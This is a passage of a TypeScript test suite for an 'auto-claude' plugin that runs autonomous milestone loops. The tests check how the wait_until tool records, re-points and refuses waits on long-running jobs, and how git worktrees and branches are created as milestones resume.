    expect(LONG.length).toBeGreaterThan(160)
    w.cmdExit.set(UNTIL, 1)
    w.cmdExit.set(ALIVE1, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] ${LONG} :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub\n`)
    await ready($)
    await w.clock.advance(1_200)
    const call = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__wait_until', ...input } as never) as Promise<{ deny?: string; result?: string }>
    expect(String((await call({ until: UNTIL, alive: ALIVE1, within: '1h', reason: 'M22 training' })).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    expect(line()).toMatchObject({ mark: ' ', after: UNTIL, base: BRL })
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} origin/main`)
    await meet($, w)
    await w.clock.advance(45 * MIN)
    expect(w.prompts.some(p => p.includes('A wait looks'))).toBe(false)
    // The job dies: two polls in a row fail, and the model is asked with no milestone current.
    w.cmdExit.set(ALIVE1, 1)
    await w.clock.advance(7 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain(LONG.slice(0, 160))
    expect(asked[0]).not.toContain(LONG)
    // Its turn relaunches the job and records the wait on it: the line is re-pointed at once.
    w.cmdExit.set(RELAUNCHED, 1)
    w.cmdExit.set(ALIVE2, 0)
    w.cmdExit.set(PROGRESS2, 0)
    w.cmdOut.set(PROGRESS2, 'epoch 1/40 loss 2.31')
    await $.turn.start({ text: `The auto-claude plugin sent a message:\n${asked[0]!}`, turnId: 'ask' } as never)
    const recorded = await call({ until: RELAUNCHED, alive: ALIVE2, progress: PROGRESS2, within: '1h', reason: 'relaunched M22 as m22b after the crash' })
    expect(recorded.deny).toBeUndefined()
    expect(recorded.result).toContain('Wait recorded')
    expect(recorded.result).toContain(LONG.slice(0, 60))
    expect(recorded.result).toContain(BRL)
    expect(asked[0]).toContain('re-points this line')
    expect(line()).toMatchObject({ mark: ' ', after: RELAUNCHED, alive: ALIVE2, progress: PROGRESS2, withinMs: 3_600_000, base: BRL })
    expect(w.files.get(LOG)!.match(/"event":"waiting"/g)).toHaveLength(1)
    expect(w.files.get(LOG)!.match(/"event":"repointed"/g)).toHaveLength(1)
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    // The relaunched job is a new wait: 90 min on, past twice the first wait's within but
    // not this one's, the line still waits, and its alive passing asks nothing more.
    await w.clock.advance(90 * MIN)
    expect(line().mark).toBe(' ')
    expect(w.prompts.filter(p => p.includes('A wait looks dead'))).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('epoch 1/40 loss 2.31'))).toBe(true)
    expect(w.notifies.some(n => n.includes(`wait re-pointed: ${LONG.slice(0, 40)}`) && n.includes(RELAUNCHED))).toBe(true)
    // Re-pointing starts no build and ends none: the run's counts read from the log stay even.
    const rec = w.store.get('auto:/repo') as { started: number; finished: number }
    expect([rec.started, rec.finished]).toEqual([2, 2])
    // It dies again: asked again, as a new wait's job.
    w.cmdExit.set(ALIVE2, 1)
    await w.clock.advance(7 * MIN)
    expect(w.prompts.filter(p => p.includes('A wait looks dead'))).toHaveLength(2)
    // Relaunched and done: the line starts again from its own branch.
    w.cmdExit.set(ALIVE2, 0)
    w.cmdExit.set(RELAUNCHED, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add /repo/worktrees/goal-03-add-returns-a-b-for-every-pair -b goal/03-add-returns-a-b-for-every-pair ${BRL}`)
    expect(w.prompts.at(-1)).toContain(`Milestone #3: ${LONG.slice(0, 40)}`)
  })

  // 2026-12-27: the late-wait notice about one line opened the turn, the loop then started
  // another milestone in it (a plan review had just been accepted), and the two wait_until
  // calls after it were taken for re-pointings of the first line, each overwriting its `after`.
  // A turn that opened before the milestone started is not the ask turn; its wait is the
  // milestone's, and only the ask turn, opened after the milestone started, re-points.
  test('a notice that opened the turn before the milestone started does not re-point the line it named: the wait is that milestone\'s (ArtifactNet, 2026-12-27)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const LINE = 'record the cache'
    const WAITING = 'test -f /data/cache.ready'
    const NEXT = 'test -f /data/index.ready'
    const OWN = 'test -s /tmp/start_beside.json'
    const WT = '/repo/worktrees/goal-01-build-the-index'
    const BR = 'goal/01-build-the-index'
    const lineOf = (condition: string) => parseQueue(w.files.get(GOALS) ?? '').find(i => i.condition === condition)!
    for (const [c, code] of [[WAITING, 1], [NEXT, 1], [OWN, 1]] as const) w.cmdExit.set(c, code)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] ${LINE} :: check: true :: after: ${WAITING} :: within: 1h\n- [ ] build the index :: check: true :: after: ${NEXT}\n`)
    await ready($)
    await w.clock.advance(1_200)
    // Nothing starts: both lines wait on their own commands.
    expect(w.adds).toHaveLength(0)
    await w.clock.advance(66 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks late'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain(LINE)
    // The notice opens the turn; the milestone starts in it once one tool call has run for half an hour (1.93.0).
    await $.turn.start({ text: asked[0]!, turnId: 'ask' } as never)
    w.cmdExit.set(NEXT, 0)
    await w.clock.advance(31 * MIN)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT} -b ${BR} origin/main`)
    const recorded = (await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: OWN, within: '1h', reason: 'the first second of a file, measured on vela' } as never)) as { deny?: string; result?: string }
    expect(recorded.deny).toBeUndefined()
    expect(recorded.result).toContain('Wait recorded')
    expect(recorded.result).toContain(BR)
    // The line the notice named keeps its own after: nothing was re-pointed at this job.
    expect(lineOf(LINE)).toMatchObject({ mark: ' ', after: WAITING, withinMs: 60 * MIN })
    expect(w.files.get(LOG)).not.toContain('"event":"repointed"')
    // The Stop puts the milestone's own line back to wait on its job, from its branch.
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(TICK)
    expect(lineOf('build the index')).toMatchObject({ mark: ' ', after: OWN, withinMs: 60 * MIN, base: BR })
  })

  test('a re-pointed wait ends no build: the run counts two started and two finished, and the line restarting from its branch is building, not idle (1.64.1)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const LINE = 'add() returns a+b for every pair'
    const BRL = 'goal/01-add-returns-a-b-for-every-pair'
    const UNTIL = 'test -f /data/m22/final.json'
    const ALIVE1 = 'tmux has-session -t m22'
    const RELAUNCHED = 'test -f /data/m22b/final.json'
    const ALIVE2 = 'tmux has-session -t m22b'
    const counts = () => {
      const r = w.store.get('auto:/repo') as { started: number; finished: number }
      return [r.started, r.finished]
    }
    w.cmdExit.set(UNTIL, 1)
    w.cmdExit.set(ALIVE1, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] ${LINE} :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub\n`)
    await ready($)
    await w.clock.advance(1_200)
    const call = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__wait_until', ...input } as never) as Promise<{ deny?: string; result?: string }>
    expect(String((await call({ until: UNTIL, alive: ALIVE1, within: '1h', reason: 'M22 training' })).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(counts()).toEqual([2, 2])
    w.cmdExit.set(ALIVE1, 1)
    await w.clock.advance(52 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(1)
    w.cmdExit.set(RELAUNCHED, 1)
    w.cmdExit.set(ALIVE2, 0)
    await $.turn.start({ text: `The auto-claude plugin sent a message:\n${asked[0]!}`, turnId: 'ask' } as never)
    expect((await call({ until: RELAUNCHED, alive: ALIVE2, within: '1h', reason: 'relaunched M22 as m22b after the crash' })).result).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    expect(w.files.get(LOG)!.match(/"event":"repointed"/g)).toHaveLength(1)
    expect(counts()).toEqual([2, 2])
    expect(w.notifies.some(n => n.includes(`wait re-pointed: ${LINE}`))).toBe(true)
    expect(w.notifies.filter(n => n.startsWith('waiting: ') || n.includes(' waiting: '))).toHaveLength(1)
    await w.clock.advance(30 * MIN)
    expect(counts()).toEqual([2, 2])
    // The relaunched job is done: the line starts again from its own branch and is being built.
    w.cmdExit.set(RELAUNCHED, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add /repo/worktrees/goal-03-add-returns-a-b-for-every-pair -b goal/03-add-returns-a-b-for-every-pair ${BRL}`)
    expect(counts()).toEqual([3, 2])
    // A long builder turn on it is building, not idle: the watchdog tells nothing.
    const told = w.notifies.length
    await $.turn.start({ text: w.prompts.at(-1)!, turnId: 'm3' } as never)
    for (let i = 0; i < 20; i++) await w.clock.advance(MIN)
    expect(w.notifies.slice(told).filter(n => n.includes('idle '))).toEqual([])
  })

  test('a waiting event marked repointed, as 1.64.1 wrote it, still ends no build when the driver reads it (1.68.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, '- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub\n')
    await ready($)
    await w.clock.advance(1_200)
    const counts = () => {
      const r = w.store.get('auto:/repo') as { started: number; finished: number }
      return [r.started, r.finished]
    }
    await w.clock.advance(TICK)
    const before = counts()
    expect(before).toEqual([1, 0])
    const old = JSON.stringify({ ts: new Date(w.clock.now()).toISOString(), event: 'waiting', goal: 'record the cache', reason: 'relaunched', after: 'test -f /data/c.done', branch: 'goal/09-record-the-cache', repointed: true })
    w.files.set(LOG, `${w.files.get(LOG) ?? ''}${old}\n`)
    await w.clock.advance(TICK)
    expect(counts()).toEqual(before)
    expect(w.notifies.some(n => n.includes('wait re-pointed: record the cache now waits on `test -f /data/c.done`'))).toBe(true)
  })

  test('a wait_until with no asked line and no current milestone is still refused, and the refusal names the waiting lines and how to fix them (1.64.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const UNTIL = 'test -f /data/cache2.done'
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    w.cmdExit.set(UNTIL, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    const call = () => $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: UNTIL, reason: 'the cache build again' } as never) as Promise<{ deny?: string; result?: string }>
    // A turn the person opened: no milestone is current, and nothing was asked.
    await $.turn.start({ text: 'please look at the cache', turnId: 'person' } as never)
    const refused = await call()
    expect(refused.result).toBeUndefined()
    expect(refused.deny).toContain('only for milestones of a running auto-claude loop')
    expect(refused.deny).toContain('"record the cache" :: after: grep -q "CACHE DONE" /data/cache.log')
    expect(refused.deny).toContain('in .claude/goals.md')
    // The driver asks about the line; a later turn of the person's does not inherit that ask.
    w.cmdExit.set(ALIVE, 1)
    await w.clock.advance(7 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(1)
    await $.turn.start({ text: asked[0]!, turnId: 'ask' } as never)
    await $.turn.start({ text: 'what did you find?', turnId: 'person-2' } as never)
    expect((await call()).deny).toContain('only for milestones of a running auto-claude loop')
    // An ask about a line that no longer waits re-points nothing.
    await $.turn.start({ text: asked[0]!, turnId: 'ask-2' } as never)
    w.files.set(GOALS, (w.files.get(GOALS) ?? '').replace('- [ ] record the cache', '- [!] record the cache'))
    expect((await call()).deny).toContain('no longer waits in .claude/goals.md')
    expect(w.files.get(GOALS)).toContain(`:: after: ${AFTER}`)
  })

  test('a turn that asked about two waiting lines re-points neither and names both (1.64.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const AFTER2 = 'test -f /data/index.done'
    const ALIVE2 = 'tmux has-session -t index'
    const UNTIL = 'test -f /data/cache2.done'
    for (const [c, code] of [[AFTER, 1], [ALIVE, 0], [AFTER2, 1], [ALIVE2, 0], [UNTIL, 1]] as const) w.cmdExit.set(c, code)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `${WAITQ}- [ ] build the index :: check: true :: after: ${AFTER2} :: alive: ${ALIVE2}\n`)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    w.cmdExit.set(ALIVE, 1)
    w.cmdExit.set(ALIVE2, 1)
    await w.clock.advance(7 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(2)
    const before = w.files.get(GOALS)
    // The engine joins prompts queued while the session was busy into one turn.
    await $.turn.start({ text: `The auto-claude plugin sent a message:\n${asked.join('\n')}`, turnId: 'asks' } as never)
    const refused = (await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: UNTIL, reason: 'relaunched' } as never)) as { deny?: string; result?: string }
    expect(refused.result).toBeUndefined()
    expect(refused.deny).toContain('asked about 2 waiting lines')
    expect(refused.deny).toContain('"record the cache"')
    expect(refused.deny).toContain('"build the index"')
    expect(w.files.get(GOALS)).toBe(before)
  })

  test('an ask turn that opens after another milestone started re-points the asked line and leaves that milestone to be built (1.68.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const AFTER2 = 'test -f /data/index.ready'
    const RELAUNCHED = 'test -f /data/cache.relaunched.done'
    const ALIVE2 = 'tmux has-session -t cache2'
    for (const [c, code] of [[AFTER, 1], [ALIVE, 0], [AFTER2, 1], [RELAUNCHED, 1], [ALIVE2, 0]] as const) w.cmdExit.set(c, code)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `${WAITQ}- [ ] build the index :: check: true :: after: ${AFTER2}\n`)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    w.cmdExit.set(ALIVE, 1)
    await w.clock.advance(7 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(1)
    // The index's wait passes before the ask's turn opens: it is being built when the turn runs.
    w.cmdExit.set(AFTER2, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.prompts.at(-1)).toContain('Milestone #2: build the index')
    await $.turn.start({ text: asked[0]!, turnId: 'ask' } as never)
    const recorded = (await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: RELAUNCHED, alive: ALIVE2, reason: 'relaunched the cache job' } as never)) as { deny?: string; result?: string }
    expect(recorded.result).toContain('Wait recorded for "record the cache"')
    const queue = () => parseQueue(w.files.get(GOALS) ?? '')
    expect(queue().find(i => i.condition === 'record the cache')).toMatchObject({ mark: ' ', after: RELAUNCHED, alive: ALIVE2 })
    expect((w.store.get('loop:/repo') as { current?: { condition: string } }).current?.condition).toBe('build the index')
    // The milestone is judged and lands as built: it was not put back to wait on the relaunched job.
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await $.turn.start({ text: w.prompts.find(p => p.includes('Milestone #2: build the index'))!, turnId: 'index' } as never)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(queue().find(i => i.condition === 'build the index')!.mark).toBe('x')
    const rec = w.store.get('auto:/repo') as { started: number; finished: number }
    expect([rec.started, rec.finished]).toEqual([2, 2])
  })

  test('a relaunched job already done in the ask turn starts its line at the next poll; uncommitted work in the line\'s old worktree is refused first (1.68.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const DONE = 'test -f /data/cache.relaunched.done'
    for (const [c, code] of [[AFTER, 1], [ALIVE, 0], [DONE, 0]] as const) w.cmdExit.set(c, code)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, WAITQ.replace(`:: alive: ${ALIVE}`, `:: alive: ${ALIVE} :: base: goal/09-record-the-cache`))
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    w.cmdExit.set(ALIVE, 1)
    await w.clock.advance(7 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks dead'))
    expect(asked).toHaveLength(1)
    await $.turn.start({ text: asked[0]!, turnId: 'ask' } as never)
    const call = () => $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: DONE, reason: 'relaunched; it finished meanwhile' } as never) as Promise<{ deny?: string; result?: string }>
    w.dirty = ' M cache.py\n'
    const refused = await call()
    w.dirty = ''
    expect(refused.deny).toContain('Commit your work first')
    expect(refused.deny).toContain('/repo/worktrees/goal-09-record-the-cache')
    expect(parseQueue(w.files.get(GOALS) ?? '').find(i => i.condition === 'record the cache')!.after).toBe(AFTER)
    const recorded = await call()
    expect(recorded.result).toContain('exits 0 already, so it starts from goal/09-record-the-cache at the next poll')
    await turnEnd($)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.adds.at(-1)).toBe('git -C /repo worktree add /repo/worktrees/goal-02-record-the-cache -b goal/02-record-the-cache goal/09-record-the-cache')
  })

  test('a wait that reads a removed milestone worktree is put to the model at once, not hours later; plan and wait_until refuse such paths (kyte-portal 2026-11-17)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const GONE = '/repo/worktrees/goal-77-milestones'
    const BROKEN = `cd ${GONE} && test -f ui/src/pages/milestones/App.svelte`
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(BROKEN, 1)
    w.missing.add(GONE)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] docs page :: check: true :: after: ${BROKEN}\n`)
    expect(String((await ready($)).result)).toContain('never passes after that worktree is removed')
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] docs page :: check: true :: after: ${AFTER}\n`)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    const call = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__wait_until', ...input } as never)
    expect((await call({ until: `test -f ${WT1}/out.json`, reason: 'x' })).deny).toContain('will not be there when this is polled')
    // The model rewrites the waiting line by hand, onto a milestone worktree.
    w.files.set(GOALS, (w.files.get(GOALS) ?? '').replace(`:: after: ${AFTER}`, `:: after: ${BROKEN}`))
    await meet($, w)
    for (let i = 0; i < 4; i++) await w.clock.advance(3 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks broken'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain(`${GONE} does not exist`)
    expect(asked[0]).toContain('git cat-file -e origin/main:<path>')
    for (let i = 0; i < 4; i++) await w.clock.advance(30 * MIN)
    expect(w.prompts.filter(p => p.includes('A wait looks broken'))).toHaveLength(1)
  })

  test('wait_until: refused when done already or uncommitted; applied at the next stop, the line waits on its branch, others go on, then it resumes there', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const UNTIL = 'test -f /data/m22/final.json'
    await planned($, w)
    const call = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__wait_until', ...input } as never)
    w.cmdExit.set(UNTIL, 0)
    expect((await call({ until: UNTIL, reason: 'M22 training' })).deny).toContain('already exits 0')
    w.cmdExit.set(UNTIL, 1)
    expect((await call({ until: UNTIL })).deny).toContain('reason is required')
    expect((await call({ until: UNTIL, reason: 'x', within: 'soon' })).deny).toContain('within must be a duration')
    w.dirty = ' M calc.py\n'
    expect((await call({ until: UNTIL, reason: 'M22 training' })).deny).toContain('Commit your work first')
    w.dirty = ''
    expect(String((await call({ until: UNTIL, alive: 'tmux has-session -t m22', within: '12h', reason: 'M22 training' })).result)).toContain('Wait recorded')
    // The stop puts the line back to wait instead of judging it.
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.evaluations).toBe(0)
    const line = parseQueue(w.files.get(GOALS) ?? '')[0]!
    expect(line).toMatchObject({ mark: ' ', condition: 'add() returns a+b', after: UNTIL, alive: 'tmux has-session -t m22', withinMs: 12 * 3_600_000, base: BR1 })
    expect(w.files.get(LOG)).toContain('"event":"waiting"')
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('waiting: add() returns a+b'))).toBe(true)
    // The other milestone is built meanwhile.
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} origin/main`)
    await meet($, w)
    for (let i = 0; i < 12; i++) await w.clock.advance(TICK)
    expect(finals(w)).toBe(0)
    w.cmdExit.set(UNTIL, 0)
    await w.clock.advance(3 * MIN + TICK)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add /repo/worktrees/goal-03-add-returns-a-b -b goal/03-add-returns-a-b ${BR1}`)
    expect(w.prompts.at(-1)).toContain('Milestone #3: add() returns a+b')
  })

  test('a wait with no within or alive is still asked about once after 2 h, and never held (it was 12 h: two overnight waits sat 10-11 h unasked, 2026-11-19)', { timeoutMs: 300_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    w.cmdExit.set(AFTER, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] record the cache :: check: true :: after: ${AFTER}\n`)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(60 * MIN)
    expect(w.prompts.some(p => p.includes('A wait looks late'))).toBe(false)
    for (let i = 0; i < 2; i++) await w.clock.advance(60 * MIN)
    const asked = w.prompts.filter(p => p.includes('A wait looks late'))
    expect(asked).toHaveLength(1)
    expect(asked[0]).toContain('it has no within of its own')
    for (let i = 0; i < 24; i++) await w.clock.advance(60 * MIN)
    expect(w.prompts.filter(p => p.includes('A wait looks late'))).toHaveLength(1)
    expect(w.files.get(GOALS)).toMatch(/- \[ \] record the cache/)
    expect(finals(w)).toBe(0)
  })

  test('a stacked milestone that waits keeps the commit it was stacked on: restarted, it is rebased off its parent before it ships', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const UNTIL = 'test -f /data/sub.ready'
    w.cmdExit.set(UNTIL, 1)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    // Milestone 2 is stacked on milestone 1, whose CI is pending.
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} ${BR1}`)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: UNTIL, reason: 'sub needs its data' } as never)).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    // Milestone 1 lands meanwhile.
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(10_000)
    expect(w.merged).toHaveLength(1)
    w.cmdExit.set(UNTIL, 0)
    await w.clock.advance(3 * MIN + TICK)
    const WT3 = '/repo/worktrees/goal-03-sub-returns-a-b'
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT3} -b goal/03-sub-returns-a-b ${BR2}`)
    await meet($, w)
    await w.clock.advance(10_000)
    expect(w.rebases).toContain(`git -C ${WT3} rebase --onto origin/main tip-of-${BR1}`)
    expect(w.merged).toHaveLength(2)
  })

  // 2026-12-15 (goal-loop.log 05:33:46): the ci line parked on a wait and 1.55.0 started in the same
  // second; the ci line's kickoff then opened a turn whose wait_until parked 1.55.0 instead.
  test('a turn opened by a milestone that is no longer current cannot record a wait on the current one (1.56.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const UNTIL = 'test -f /data/m22/final.json'
    w.cmdExit.set(UNTIL, 1)
    await planned($, w)
    const kickoff1 = w.prompts.at(-1)!
    expect(kickoff1).toContain('Milestone #1: add() returns a+b')
    await $.turn.start({ text: kickoff1, turnId: 't1' } as never)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: UNTIL, reason: 'M22 training' } as never)).result)).toContain('Wait recorded')
    await $.classic.Stop(STOP)
    await w.clock.advance(TICK)
    const kickoff2 = w.prompts.at(-1)!
    expect(kickoff2).toContain('Milestone #2: sub() returns a-b')
    w.cmdExit.set('test -f /data/other', 1)
    // #1's kickoff reaches the session late, after #2 started.
    await $.turn.start({ text: kickoff1, turnId: 't1-late' } as never)
    const stale = (await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: 'test -f /data/other', reason: 'x' } as never)) as { deny?: string }
    expect(stale.deny).toContain('Milestone #1 is no longer current')
    expect(stale.deny).toContain('#2')
    expect(stale.deny).toContain(WT2)
    // #2's own kickoff is queued behind this turn, so its Stop hands nothing over (1.85.0).
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.files.get(LOG)).not.toContain('"event":"unmet"')
    expect(w.files.get(LOG)).toContain('"event":"kickoff-unread"')
    expect(parseQueue(w.files.get(GOALS) ?? '')[1]).toMatchObject({ mark: ' ', condition: 'sub() returns a-b' })
    expect(parseQueue(w.files.get(GOALS) ?? '')[1]!.after).toBeUndefined()
    // #2's own kickoff opens the next turn, and the wait it records is #2's.
    await $.turn.start({ text: kickoff2, turnId: 't2' } as never)
    expect(String((await $.tool.call({ tool: 'mcp__auto-claude__wait_until', until: 'test -f /data/other', reason: 'y' } as never)).result)).toContain('Wait recorded')
  })

  // defer_goal reads the current milestone the same way wait_until does (goal-loop.log 2026-12-15 05:35:52).
  const logCount = (w: W, event: string) => (w.files.get(LOG) ?? '').split(`"event":"${event}"`).length - 1
  const opens = ($: Engine, text: string, turnId: string) => $.turn.start({ text, turnId } as never)
  // The first milestone starts while a turn the person opened goes on: its kickoff is queued behind that turn.
  async function startedBehind($: Engine, w: W): Promise<string> {
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await opens($, 'how is it going?', 'person0')
    await w.clock.advance(1_200)
    expect(w.prompts.at(-1)).toContain('Milestone #1: add() returns a+b')
    return w.prompts.at(-1)!
  }

  // 1.93.0: a turn of auto-claude's own may still write the plan after the driver has what it needs to go on.
  const FRAMED = 'The auto-claude plugin sent a message:\n'
  const note = ($: Engine) => $.tool.call({ tool: 'Edit', file_path: '/repo/.claude/auto-plan.md', old_string: '## Decisions\n', new_string: '## Decisions\n- late\n' } as never) as Promise<{ deny?: string }>
  const ticks = async (w: W, n: number) => {
    for (let i = 0; i < n; i++) await w.clock.advance(TICK)
  }
  async function acceptedIn($: Engine, w: W, opener: string) {
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await opens($, opener, 'plan')
    await ready($)
  }

  for (const opener of [`${FRAMED}[auto-claude] The person started an autonomous run`, 'plan it yourself and go']) {
    test(`no milestone starts while the turn that planned goes on, so what it writes late is kept; the first one starts as it ends (1.93.0): ${opener.slice(-20)}`, { timeoutMs: 60_000 }, async ($, on) => {
      const w = world(on)
      await acceptedIn($, w, opener)
      await ticks(w, 20)
      expect(w.adds).toHaveLength(0)
      expect((await note($)).deny).toBeUndefined()
      await $.classic.Stop(STOP)
      await turnEnd($)
      await w.clock.advance(1_200)
      expect(w.adds.at(-1)).toContain(WT1)
      expect(w.prompts.at(-1)).toContain('Milestone #1')
      expect(logCount(w, 'kickoff-unread')).toBe(0)
    })
  }

  test('a planning turn whose end was never seen holds the run back for half an hour after its last sign of life, no longer (1.93.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await acceptedIn($, w, '[auto-claude] Plan this run.')
    await ticks(w, 50)
    await $.tool.call({ tool: 'Bash', command: 'git log -1' } as never)
    await ticks(w, 50)
    expect(w.adds).toHaveLength(0)
    await ticks(w, 12)
    expect(w.adds.at(-1)).toContain(WT1)
  })

  test('neither a milestone whose wait ends nor the final check starts under a turn that asks about a wait (1.93.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    const GO = 'test -f /data/go'
    w.cmdExit.set(GO, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE.replace('test_sub', `test_sub :: after: ${GO}`))
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await turnEnd($)
    await ticks(w, 2)
    await opens($, `${FRAMED}[auto-claude] A wait looks dead: "sub() returns a-b"`, 'ask')
